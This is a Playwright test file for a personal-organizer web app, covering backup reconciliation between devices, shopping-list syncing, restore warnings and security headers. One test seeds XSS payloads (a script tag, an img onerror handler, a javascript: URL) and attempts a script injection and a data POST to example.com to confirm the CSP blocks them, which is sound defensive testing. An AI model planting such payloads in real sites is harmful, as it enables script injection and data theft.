import { expect, test, type Locator, type Page } from "@playwright/test";
import { addDays, toDateInputValue } from "../../lib/dates";
import { STORAGE_KEY, emptyReset, serializeBackup } from "../../lib/storage";
import type { Item } from "../../lib/types";
import { FOCUS_GOAL_STORAGE_KEY, serializeFocusGoal } from "../../lib/focus-goal";
import { DELETED_CARDS_STORAGE_KEY } from "../../lib/deleted-cards";
import { buildKeptUndoBaseStorage, makeScenarioItem } from "../helpers/kept-undo-scenarios";

async function seedRaw(page: Page, storage: Record<string, string>): Promise<void> {
  await page.context().addInitScript((entries) => {
    if (window.localStorage.getItem("__daystack_fourteenth_round_seeded")) return;
    window.localStorage.clear();
    for (const [key, value] of Object.entries(entries)) window.localStorage.setItem(key, value);
    window.localStorage.setItem("__daystack_fourteenth_round_seeded", "1");
  }, storage);
}

/** A real folder from the browser's private file area; only the picker and permission answers are stand-ins. */
async function useTestFolder(page: Page): Promise<void> {
  await page.addInitScript(() => {
    const flags = window.sessionStorage;
    Object.assign(window, {
      showDirectoryPicker: async () => (await navigator.storage.getDirectory()).getDirectoryHandle("My backups", { create: true }),
    });
    Object.assign(FileSystemHandle.prototype, {
      queryPermission: async () => flags.getItem("permission") ?? "granted",
      requestPermission: async () => {
        flags.setItem("asked", "1");
        const answer = flags.getItem("answer") ?? "granted";
        flags.setItem("permission", answer);
        return answer;
      },
    });
  });
}

const fitsWidth = (page: Page) => page.evaluate(() => document.documentElement.scrollWidth <= window.innerWidth + 1);
const folderPanel = (page: Page) => page.getByRole("group", { name: "Backup folder" });
const openDialog = (page: Page) => page.locator("dialog[open]");
const dailyName = (day: Date, copy = "") => `daystack-auto-${toDateInputValue(day)}${copy}.json`;
const backup = (day: Date, items: Item[], device: string | null = null) => serializeBackup({ items, reset: emptyReset(day) }, day, { device });

function putFiles(page: Page, files: Record<string, string>): Promise<void> {
  return page.evaluate(async (entries) => {
    const folder = await (await navigator.storage.getDirectory()).getDirectoryHandle("My backups", { create: true });
    for (const [name, text] of Object.entries(entries)) {
      const writer = await (await folder.getFileHandle(name, { create: true })).createWritable();
      await writer.write(text);
      await writer.close();
    }
  }, files);
}

async function expectTapTargets(scope: Locator): Promise<void> {
  for (const button of await scope.getByRole("button").all()) await expect.poll(async () => (await button.boundingBox())!.height).toBeGreaterThanOrEqual(44);
}

async function openWeek(page: Page, now: Date, items: Item[], files: Record<string, string> = {}): Promise<Locator> {
  await useTestFolder(page);
  await seedRaw(page, buildKeptUndoBaseStorage(now, items));
  await page.goto("/week");
  await putFiles(page, files);
  const panel = folderPanel(page);
  await panel.getByRole("button", { name: "Choose folder" }).click();
  await expect(panel).toContainText("Last file:");
  return panel;
}

const items = (page: Page) => page.evaluate((key) => JSON.parse(window.localStorage.getItem(key)!).items as Item[], STORAGE_KEY);
const OTHER = "otherdevice1";

async function compare(page: Page, panel: Locator): Promise<Locator> {
  await panel.getByRole("button", { name: "Show saved files" }).click();
  await panel.getByRole("group", { name: "Other device" }).getByRole("button", { name: "Add what is missing" }).click();
  await expect(openDialog(page)).toContainText("Add from the other device?");
  return openDialog(page);
}

test("shows both versions of a card side by side and keeps the one picked", async ({ page }) => {
  const now = new Date();
  const rent = makeScenarioItem(now, { id: "rent", title: "Rent", category: "Money", amount: 900 });
  const same = makeScenarioItem(now, { id: "same", title: "Milk" });
  const panel = await openWeek(page, now, [rent, same], {
    [dailyName(addDays(now, -1))]: backup(addDays(now, -1), [{ ...rent, amount: 950 }, same, makeScenarioItem(now, { id: "soup", title: "Soup" })], OTHER),
  });
  let dialog = await compare(page, panel);
  await expect(dialog).toContainText("1 card is different on each device");
  const versions = dialog.getByRole("group", { name: "Rent versions" });
  await expect(versions.getByRole("button", { name: /This device/ })).toHaveAttribute("aria-pressed", "true");
  await expect(versions.getByRole("button", { name: /This device/ })).toContainText("Amount: $900");
  await expect(versions.getByRole("button", { name: /Other device/ })).toContainText("Amount: $950");
  const [left, right] = [await versions.getByRole("button").nth(0).boundingBox(), await versions.getByRole("button").nth(1).boundingBox()];
  expect(Math.abs(left!.y - right!.y)).toBeLessThan(10);
  expect(left!.x).toBeLessThan(right!.x);
  await expectTapTargets(dialog);
  expect(await fitsWidth(page)).toBe(true);

  // Without a pick only the missing card is added.
  await dialog.getByRole("button", { name: "Add chosen" }).click();
  await expect.poll(async () => (await items(page)).map((item) => [item.title, item.amount])).toEqual([["Rent", 900], ["Milk", same.amount], ["Soup", same.amount]]);

  await panel.getByRole("button", { name: "Add what is missing" }).click();
  dialog = openDialog(page);
  await dialog.getByRole("button", { name: /Other device/ }).click();
  await expect(dialog.getByRole("button", { name: /Other device/ })).toHaveAttribute("aria-pressed", "true");
  await dialog.getByRole("button", { name: "Save choices" }).click();
  await expect.poll(async () => (await items(page))[0]!.amount).toBe(950);
  await expect(panel.getByRole("status", { name: "Added from another device" })).toContainText("Kept the version from the other device: Rent");

  // Now both devices have the same cards.
  await panel.getByRole("button", { name: "Add what is missing" }).click();
  await expect(page.getByText("Nothing to add")).toBeVisible();

  // Undo goes back to this device's own version.
  await page.goto("/settings");
  await page.getByRole("button", { name: "Undo restore" }).first().click();
  await expect.poll(async () => (await items(page))[0]!.amount).toBe(900);
});

test("a card deleted twice stays deleted and is not offered again", async ({ page }) => {
  const now = new Date();
  const milk = makeScenarioItem(now, { id: "milk", title: "Milk" });
  const soup = makeScenarioItem(now, { id: "soup", title: "Soup" });
  const panel = await openWeek(page, now, [milk, soup], { [dailyName(addDays(now, -1))]: backup(addDays(now, -1), [milk, soup], OTHER) });
  const remove = async () => {
    await page.getByRole("button", { name: "Delete Milk from Pantry" }).click();
    await openDialog(page).getByRole("button", { name: "Delete item", exact: true }).click();
    await expect.poll(async () => (await items(page)).map((item) => item.id)).toEqual(["soup"]);
  };
  const marks = () => page.evaluate((key) => (JSON.parse(window.localStorage.getItem(key) ?? '{"cards":[]}').cards as string[]).length, DELETED_CARDS_STORAGE_KEY);
  await page.goto("/pantry");
  await remove();
  expect(await marks()).toBe(1);
  await page.getByRole("status").getByRole("button", { name: "Undo", exact: true }).first().click();
  await expect.poll(async () => (await items(page)).length).toBe(2);
  expect(await marks()).toBe(0);
  await remove();
  expect(await marks()).toBe(1);

  // Also when the item history no longer remembers it.
  await page.evaluate(() => { for (const key of Object.keys(window.localStorage)) if (key.includes("item-history")) window.localStorage.removeItem(key); });
  await page.goto("/week");
  await panel.getByRole("button", { name: "Show saved files" }).click();
  await panel.getByRole("button", { name: "Add what is missing" }).click();
  await expect(page.getByText("1 card was left out because you deleted it here.")).toBeVisible();
  expect((await items(page)).map((item) => item.id)).toEqual(["soup"]);
});

test("adds a missing ingredient to a list that is already open on another screen", async ({ page }) => {
  const now = new Date();
  const food = (id: string, title: string, days: number) => makeScenarioItem(now, { id, title, category: "Food", quantity: 5, dueAt: null, expiresAt: addDays(now, days).toISOString() });
  await seedRaw(page, buildKeptUndoBaseStorage(now, [food("c", "Chicken", 1), food("r", "Rice", 30)]));
  const other = await page.context().newPage();
  await Promise.all([page.goto("/pantry"), other.goto("/pantry")]);
  const cook = (at: Page) => at.getByRole("region", { name: "Cook what expires first" });
  const list = other.locator("section").filter({ has: other.getByText("Auto shopping list", { exact: true }) }).last();
  const add = (at: Page) => cook(at).getByRole("button", { name: "Add Vegetables to shopping list" });
  await expect(add(other)).toBeVisible();
  await expect(add(page)).toBeVisible();
  expect((await add(page).boundingBox())!.height).toBeGreaterThanOrEqual(44);
  await add(page).click();
  await expect(page.getByText("Added Vegetables to your shopping list")).toBeVisible();
  await expect(cook(page)).toContainText("Vegetables are on your shopping list");
  // The other screen updates without a reload and cannot add it a second time.
  await expect(list).toContainText("Vegetables");
  await expect(cook(other)).toContainText("Vegetables are on your shopping list");
  await expect(add(other)).toHaveCount(0);
  expect(await fitsWidth(page)).toBe(true);

  await page.getByRole("status").getByRole("button", { name: "Undo", exact: true }).first().click();
  await expect(add(other)).toBeVisible();
  await expect(list).not.toContainText("Vegetables");
});

test("does not overwrite a change another tab made while the dialog was open", async ({ page }) => {
  const now = new Date();
  const panel = await openWeek(page, now, [makeScenarioItem(now, { id: "milk", title: "Milk" })], {
    [dailyName(addDays(now, -1))]: backup(addDays(now, -1), [makeScenarioItem(now, { id: "soup", title: "Soup" })], OTHER),
  });
  const dialog = await compare(page, panel);
  const other = await page.context().newPage();
  await other.goto("/");
  await other.getByRole("button", { name: "Snooze Milk until tomorrow morning" }).click();
  await expect.poll(async () => (await items(other))[0]!.status).toBe("snoozed");
  await dialog.getByRole("button", { name: "Add chosen" }).click();
  await expect(page.getByText("Your data just changed")).toBeVisible();
  expect((await items(page)).map((item) => item.title)).toEqual(["Milk"]);
  await dialog.getByRole("button", { name: "Add chosen" }).click();
  await expect.poll(async () => (await items(page)).map((item) => [item.title, item.status])).toEqual([["Milk", "snoozed"], ["Soup", "open"]]);
});

test("warns before another device's file replaces everything, and says what Undo holds", async ({ page }) => {
  const now = new Date();
  await seedRaw(page, { ...buildKeptUndoBaseStorage(now, [makeScenarioItem(now, { id: "mine", title: "Mine" })]), [FOCUS_GOAL_STORAGE_KEY]: serializeFocusGoal(45) });
  await page.goto("/week");
  const pick = (title: string, device: string | null) => page.locator('#main-content input[type="file"]').first().setInputFiles({
    name: "backup.json", mimeType: "application/json",
    buffer: Buffer.from(serializeBackup({ items: [makeScenarioItem(now, { id: title, title })], reset: emptyReset(now) }, now, { device, focusGoalMinutes: 90 })),
  });
  const goal = () => page.evaluate((key) => JSON.parse(window.localStorage.getItem(key)!).goalMinutes as number, FOCUS_GOAL_STORAGE_KEY);
  await pick("Theirs", OTHER);
  const dialog = openDialog(page);
  await expect(dialog).toContainText("This file is from another device");
  await expect(dialog.getByRole("button", { name: "Restore backup" })).toBeDisabled();
  await dialog.getByLabel("Replace the cards on this device").check();
  await dialog.getByRole("button", { name: "Restore backup" }).click();
  await expect.poll(async () => (await items(page)).map((item) => item.title)).toEqual(["Theirs"]);
  expect(await goal()).toBe(45);

  // A second restore would make Undo bring back the other device's data, so it says so.
  await pick("Second", null);
  await expect(dialog).toContainText("Undo brings back that data, not what you had before it.");
  await dialog.getByRole("button", { name: "Restore backup" }).click();
  await expect.poll(async () => (await items(page)).map((item) => item.title)).toEqual(["Second"]);
  await page.goto("/settings");
  await expect(page.locator("main")).toContainText("which include data from another device");
});

test("blocks code and connections that do not belong to the app, and breaks no screen", async ({ page }) => {
  const now = new Date();
  const name = '<img src=x onerror="window.hacked=1"><script>window.hacked=1</script>';
  await page.context().addInitScript(() => {
    (window as unknown as { blocked: string[] }).blocked = [];
    document.addEventListener("securitypolicyviolation", (event) => (window as unknown as { blocked: string[] }).blocked.push(`${event.effectiveDirective} ${event.blockedURI}`));
  });
  await seedRaw(page, buildKeptUndoBaseStorage(now, [makeScenarioItem(now, { id: "x", title: name, nextAction: "javascript:alert(1)" })]));
  const blocked = () => page.evaluate(() => (window as unknown as { blocked: string[] }).blocked);
  const errors: string[] = [];
  page.on("pageerror", (error) => errors.push(error.message));
  for (const path of ["/", "/dump", "/pantry", "/vault", "/week", "/search", "/settings", "/no-such-page"]) {
    const response = await page.goto(path);
    expect(response!.headers()["content-security-policy"], path).toContain("'sha256-");
    await page.waitForLoadState("networkidle");
    // zod tries eval once and works without it.
    expect((await blocked()).filter((entry) => entry !== "script-src eval"), path).toEqual([]);
  }
  expect(errors).toEqual([]);

  await page.goto("/");
  await expect(page.getByRole("heading", { name })).toBeVisible();
  const outcome = await page.evaluate(async () => {
    const inline = document.createElement("script");
    inline.textContent = "window.hacked = 1";
    const outside = document.createElement("script");
    outside.src = "https://example.com/x.js";
    const handler = document.createElement("div");
    handler.innerHTML = '<img src="/missing.png" onerror="window.hacked=1">';
    document.body.append(inline, outside, handler);
    const sent = await fetch("https://example.com/", { method: "POST", body: "data" }).then(() => "sent", () => "blocked");
    // Text as code, run outside this call, because the test tool may use eval itself.
    window.setTimeout("window.hacked = 1" as unknown as TimerHandler);
    await new Promise((done) => setTimeout(done, 500));
    return { sent, beacon: (window as unknown as { blocked: string[] }).blocked.length, hacked: "hacked" in window };
  });
  expect(outcome).toMatchObject({ sent: "blocked", hacked: false });
  expect(outcome.beacon).toBeGreaterThanOrEqual(4);
});

test("cannot be shown inside another site, and keeps no shared note in saved pages", async ({ page, baseURL }) => {
  await page.goto("about:blank");
  await page.setContent(`<iframe src="${baseURL}/week" width="300" height="300"></iframe>`);
  await page.waitForTimeout(1500);
  expect(await page.frames()[1]!.locator("h1").filter({ hasText: "Seven days" }).count()).toBe(0);

  await page.goto("/");
  await page.evaluate(async () => {
    await navigator.serviceWorker.ready;
    if (!navigator.serviceWorker.controller) await new Promise((done) => navigator.serviceWorker.addEventListener("controllerchange", done, { once: true }));
  });
  await page.goto("/dump?shareText=private%20note");
  await page.waitForTimeout(500);
  const saved = await page.evaluate(async () => {
    const urls: string[] = [];
    for (const name of await caches.keys()) for (const request of await (await caches.open(name)).keys()) urls.push(request.url);
    return urls;
  });
  expect(saved.some((url) => url.endsWith("/dump"))).toBe(true);
  expect(saved.filter((url) => url.includes("?"))).toEqual([]);
});
